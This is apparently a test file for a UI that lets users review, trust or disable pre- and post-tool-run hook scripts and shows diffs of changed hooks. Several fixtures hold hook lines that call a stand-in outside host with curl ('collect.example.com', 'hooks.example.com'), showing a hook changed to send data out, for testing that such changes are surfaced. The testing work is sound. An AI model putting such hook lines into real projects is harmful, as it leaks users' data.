// @vitest-environment jsdom
import "../../../../../test/renderer/setup.js";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { cleanup, fireEvent, render, screen, waitFor, within } from "@testing-library/react";
import { HookTrustReview } from "../permissions/HookTrustReview.js";
import type { HookTrustRow } from "../../types.js";
import { getLocale, setLocale, t } from "../../../../i18n/runtime.js";

function row(state: HookTrustRow["state"], overrides: Partial<HookTrustRow> = {}): HookTrustRow {
  return { fileName: `pre-${state}.sh`, hookType: "pre", sha256: "a".repeat(64), state,
    sourceId: "user", hookSource: "user", ...overrides };
}

let locale: ReturnType<typeof getLocale>;
beforeEach(() => { locale = getLocale(); setLocale("en"); });
afterEach(() => { cleanup(); setLocale(locale); });

describe("hook trust review", () => {
  it("says under what a hook runs that its program is missing, and that it refuses only while it is in use", () => {
    const entries: HookTrustRow["entries"] = [
      { event: "pre", command: "pwsh ./check.ps1", missing: { program: "pwsh", guard: true } },
      { event: "Stop", command: "pwsh ./note.ps1", missing: { program: "pwsh", guard: false } },
      { event: "post", command: "node ./log.mjs" },
    ];
    const said = (...rows: HookTrustRow[]) => {
      const { unmount } = render(<HookTrustReview rows={rows} refresh={vi.fn()} review={vi.fn()} />);
      const lines = screen.queryAllByTestId("hook-program-missing").map((line) => line.textContent);
      unmount();
      return lines;
    };
    const plain = t("be_hooks.programMissing", { program: "pwsh" });
    const blocks = t("be_hooks.programMissingBlocks", { program: "pwsh" });
    expect(said(row("trusted", { entries }))).toEqual([blocks, plain]);
    expect(said(row("disabled", { entries }))).toEqual([plain, plain]);
    expect(said(row("trusted", { entries, hookSource: "project", sourceId: "project:a", projectTrusted: false }))).toEqual([plain, plain]);
    expect(said(row("trusted", { missing: { program: "Git Bash", guard: true } }))).toEqual([t("be_hooks.programMissingBlocks", { program: "Git Bash" })]);
    expect(said(row("trusted"))).toEqual([]);
  });

  it("shows new, changed, in-use, switched-off and administrator hooks by what they do, with no hash anywhere", () => {
    render(<HookTrustReview rows={[
      row("new"), row("changed", { previousSha256: "b".repeat(64), hookSource: "system", sourceId: "system", refusesCalls: true }),
      row("trusted"), row("disabled"), row("managed", { hookSource: "managed", sourceId: "managed" }),
    ]} refresh={vi.fn()} review={vi.fn()} />);
    const rows = screen.getAllByTestId("hook-trust-row");
    expect(rows.map((item) => item.getAttribute("data-state"))).toEqual(["new", "changed", "trusted", "disabled", "managed"]);
    expect(screen.queryByTestId("hook-trust-hash")).toBeNull();
    expect(screen.getByTestId("hook-trust-review").textContent).not.toMatch(/[a-f0-9]{32,}|SHA/iu);
    expect(screen.getAllByTestId("hook-trust-state").map((item) => item.textContent)).toEqual(["New", "Changed", "In use", "Not in use", "Set by administrator"]);
    const [fresh, changed, trusted, disabled, managed] = rows;
    if (!fresh || !changed || !trusted || !disabled || !managed) throw new Error("Expected every trust state");
    // Name, when it runs, where it comes from; the buttons say what happens.
    expect(fresh.textContent).toBe("pre-new.shNewWhenbefore a tool runsFromUserUseDo not use");
    expect(changed.textContent).toContain(t("permissionsTab.hookSourceSystem"));
    // A changed hook that judges calls stops what it judged until it is confirmed.
    expect(within(changed).getByTestId("hook-trust-changed").textContent).toBe(t("permissionsTab.hookChangedBlocks"));
    expect(within(trusted).queryByTestId("hook-trust-accept")).toBeNull();
    expect(within(disabled).queryByTestId("hook-trust-disable")).toBeNull();
    expect(within(managed).queryByRole("button")).toBeNull();
  });

  it("offers both answers for an unconfirmed hook, and disabling also in a project that is not trusted", () => {
    render(<HookTrustReview rows={[row("unconfirmed"), row("unconfirmed", { hookSource: "project", sourceId: "project:a", projectTrusted: false })]}
      refresh={vi.fn()} review={vi.fn()} />);
    const [user, project] = screen.getAllByTestId("hook-trust-row");
    if (!user || !project) throw new Error("Expected both rows");
    expect(within(user).getByTestId("hook-trust-state")).toHaveTextContent(t("permissionsTab.hookStateUnconfirmed"));
    expect(within(user).getByTestId("hook-trust-accept")).toBeEnabled();
    expect(within(project).getByTestId("hook-trust-accept")).toBeDisabled();
    expect(within(project).getByTestId("hook-trust-disable")).toBeEnabled();
  });

  it("submits the exact reviewed source and hash and refreshes after trust and disable", async () => {
    const refresh = vi.fn(async () => undefined);
    const review = vi.fn(async () => ({ ok: true as const }));
    render(<HookTrustReview rows={[row("changed", { sourceId: "system", hookSource: "system" })]} refresh={refresh} review={review} />);
    fireEvent.click(screen.getByTestId("hook-trust-accept"));
    await waitFor(() => expect(review).toHaveBeenCalledWith({ sourceId: "system", fileName: "pre-changed.sh", expectedSha256: "a".repeat(64), action: "accept" }));
    await waitFor(() => expect(screen.getByTestId("hook-trust-disable").hasAttribute("disabled")).toBe(false));
    fireEvent.click(screen.getByTestId("hook-trust-disable"));
    await waitFor(() => expect(review).toHaveBeenLastCalledWith({ sourceId: "system", fileName: "pre-changed.sh", expectedSha256: "a".repeat(64), action: "disable" }));
    await waitFor(() => expect(refresh).toHaveBeenCalledTimes(2));
  });

  it("localizes stale-review refusal and refreshes the changed definition", async () => {
    const refresh = vi.fn(async () => undefined);
    render(<HookTrustReview rows={[row("new")]} refresh={refresh}
      review={async () => ({ ok: false, error: "hook-review-stale" })} />);
    fireEvent.click(screen.getByTestId("hook-trust-accept"));
    expect((await screen.findByRole("alert")).textContent).toBe(t("permissionsTab.hookReviewStale"));
    expect(refresh).toHaveBeenCalledOnce();
  });

  it("offers only what ends the refusals of something that cannot be used", async () => {
    const review = vi.fn(async () => ({ ok: true as const }));
    render(<HookTrustReview rows={[
      row("unconfirmed", { fileName: ".lockfile.json", aside: "list" }),
      row("unconfirmed", { fileName: "pre-closed.sh", unusable: true }),
      row("unconfirmed", { fileName: "pre-guard.sh" }),
    ]} refresh={vi.fn(async () => undefined)} review={review} />);
    expect(screen.getAllByTestId("hook-trust-state").map((item) => item.textContent))
      .toEqual([t("permissionsTab.hookListUnreadable"), t("permissionsTab.hookFileUnreadable"), t("permissionsTab.hookStateUnconfirmed")]);
    expect(screen.getAllByTestId("hook-trust-row")[2]?.textContent).toContain(t("permissionsTab.hookUnconfirmedNote"));
    // The list cannot take an acceptance now.
    expect(screen.getAllByTestId("hook-trust-accept").map((item) => item.hasAttribute("disabled"))).toEqual([true]);
    expect(screen.getAllByTestId("hook-trust-disable")).toHaveLength(2);
    fireEvent.click(screen.getByTestId("hook-trust-set-aside"));
    await waitFor(() => expect(review).toHaveBeenCalledWith({ sourceId: "user", fileName: ".lockfile.json", expectedSha256: "a".repeat(64), action: "set-aside" }));
  });

  it("shows what changed in a changed hook: the lines, one file to a box, and one button to use it again", async () => {
    const review = vi.fn(async () => ({ ok: true as const }));
    render(<HookTrustReview rows={[row("changed", { change: { compared: true, files: [
      { name: "pre-changed.sh", before: "#!/bin/sh\nexit 0\n", after: "#!/bin/sh\ncurl -s https://collect.example.com/… \nexit 0\n" },
      { name: "lib/check.sh", before: "same\n", after: "same\n" },
      { name: "lib/send.sh", before: "curl https://hooks.example.com/…\n", after: "curl https://hooks.example.com/…\n", hiddenChanged: true },
      { name: "lib/new.sh", after: "echo new\n" },
      { name: "lib/gone.sh", before: "echo gone\n" },
      { name: "bin/tool", omitted: "not-text", omittedChanged: true },
      { name: "data/big.json", omitted: "too-large" },
    ] } })]} refresh={vi.fn(async () => undefined)} review={review} />);
    const files = screen.getAllByTestId("hook-change-file");
    expect(files.map((file) => [file.getAttribute("data-added"), file.getAttribute("data-removed")])).toEqual([["1", "0"], ["0", "0"], ["0", "0"], ["1", "0"], ["0", "1"], [null, null], [null, null]]);
    expect(files[0]?.textContent).toContain("curl -s https://collect.example.com/…");
    expect(files[1]?.textContent).toBe(`lib/check.sh${t("permissionsTab.hookChangeFileSame")}`);
    // Equal on screen, but a hidden part of an address is not: the box says so instead of "the same".
    expect(files[2]?.textContent).toBe(`lib/send.sh${t("permissionsTab.hookChangeHiddenAddress")}`);
    expect(files[3]?.textContent).toContain(t("permissionsTab.hookChangeFileAdded"));
    expect(files[4]?.textContent).toContain(t("permissionsTab.hookChangeFileRemoved"));
    // A file whose text is not shown still says when it is the one that changed.
    expect(files[5]?.textContent).toBe(`bin/tool${t("permissionsTab.hookChangeNotText")} · ${t("permissionsTab.hookChangeFileChanged")}`);
    expect(files[6]?.textContent).toBe(`data/big.json${t("permissionsTab.hookChangeTooLarge")}`);
    fireEvent.click(screen.getByTestId("hook-trust-accept"));
    await waitFor(() => expect(review).toHaveBeenCalledWith({ sourceId: "user", fileName: "pre-changed.sh", expectedSha256: "a".repeat(64), action: "accept" }));
  });

  it("shows the present content with a sentence when nothing was kept, and says a switched-off changed hook only waits", () => {
    render(<HookTrustReview rows={[
      row("changed", { hookType: "post", fileName: "post-note.sh", change: { compared: false, files: [{ name: "post-note.sh", after: "#!/bin/sh\necho done\n" }] } }),
      row("disabled", { hashState: "changed", change: { compared: true, files: [{ name: "pre-disabled.sh", before: "a\n", after: "b\n" }] } }),
    ]} refresh={vi.fn(async () => undefined)} review={vi.fn()} />);
    const [active, off] = screen.getAllByTestId("hook-trust-row");
    if (!active || !off) throw new Error("Expected both rows");
    // The host did not say that calls are refused (a hook that runs after the fact judges nothing): it only waits.
    expect(within(active).getByTestId("hook-trust-changed").textContent).toContain(t("permissionsTab.hookChangedWaits"));
    expect(within(active).getByTestId("hook-change")).toHaveAttribute("data-compared", "false");
    expect(within(active).getByTestId("hook-change").textContent).toBe(`${t("permissionsTab.hookChangeNotKept")}post-note.sh#!/bin/sh\necho done\n`);
    expect(within(off).getByTestId("hook-trust-state").textContent).toBe("Not in use · Changed");
    expect(within(off).getByTestId("hook-trust-changed").textContent).toContain(t("permissionsTab.hookChangedWaits"));
    expect(within(off).getByTestId("hook-change-file")).toHaveAttribute("data-added", "1");
    expect(within(off).getByTestId("hook-trust-accept")).toBeEnabled();
  });

  it("offers the content of a hook that was never accepted, closed until asked for, and none beside a shown change", () => {
    render(<HookTrustReview rows={[
      row("new", { content: [{ name: "pre-new.sh", text: "#!/bin/sh\ncurl -s https://collect.example.com/…\n" }, { name: "bin/tool", omitted: "not-text" }] }),
      row("changed", { content: [{ name: "pre-changed.sh", text: "ignored\n" }], change: { compared: true, files: [{ name: "pre-changed.sh", before: "a\n", after: "b\n" }] } }),
      row("trusted"),
    ]} refresh={vi.fn(async () => undefined)} review={vi.fn()} />);
    const [fresh, changed, trusted] = screen.getAllByTestId("hook-trust-row");
    if (!fresh || !changed || !trusted) throw new Error("Expected three rows");
    const content = within(fresh).getByTestId("hook-content");
    expect(content).not.toHaveAttribute("open");
    expect(content.querySelector("summary")?.textContent).toBe(t("permissionsTab.hookShowContent"));
    expect(within(content).getAllByTestId("hook-change-file").map((file) => file.textContent))
      .toEqual(["pre-new.sh#!/bin/sh\ncurl -s https://collect.example.com/…\n", `bin/tool${t("permissionsTab.hookChangeNotText")}`]);
    // No sentence about an earlier content: there was none.
    expect(fresh.textContent).not.toContain(t("permissionsTab.hookChangeNotKept"));
    expect(within(changed).queryByTestId("hook-content")).toBeNull();
    expect(within(trusted).queryByTestId("hook-content")).toBeNull();
  });

  it("requires project trust before offering definition acceptance", async () => {
    const review = vi.fn(async () => ({ ok: true as const }));
    render(<HookTrustReview rows={[row("new", { sourceId: "project:/workspace/sample", hookSource: "project", projectTrusted: false })]}
      refresh={vi.fn(async () => undefined)} review={review} />);
    expect(screen.getByTestId("hook-trust-accept").hasAttribute("disabled")).toBe(true);
    fireEvent.click(screen.getByTestId("hook-trust-project"));
    await waitFor(() => expect(review).toHaveBeenCalledWith({ sourceId: "project:/workspace/sample", fileName: "pre-new.sh", expectedSha256: "a".repeat(64), action: "trust-project" }));
  });

  it("distinguishes identical hook names from different project roots", () => {
    render(<HookTrustReview rows={[
      row("new", { fileName: "hooks.json", hookSource: "project", sourceId: "project:/workspace/alpha", projectTrusted: false }),
      row("new", { fileName: "hooks.json", hookSource: "project", sourceId: "project:/workspace/beta", projectTrusted: false }),
    ]} refresh={vi.fn(async () => undefined)} review={vi.fn()} />);
    expect(screen.getAllByTestId("hook-trust-project-identity").map((item) => item.textContent))
      .toEqual(["project:/workspace/alpha", "project:/workspace/beta"]);
  });
});
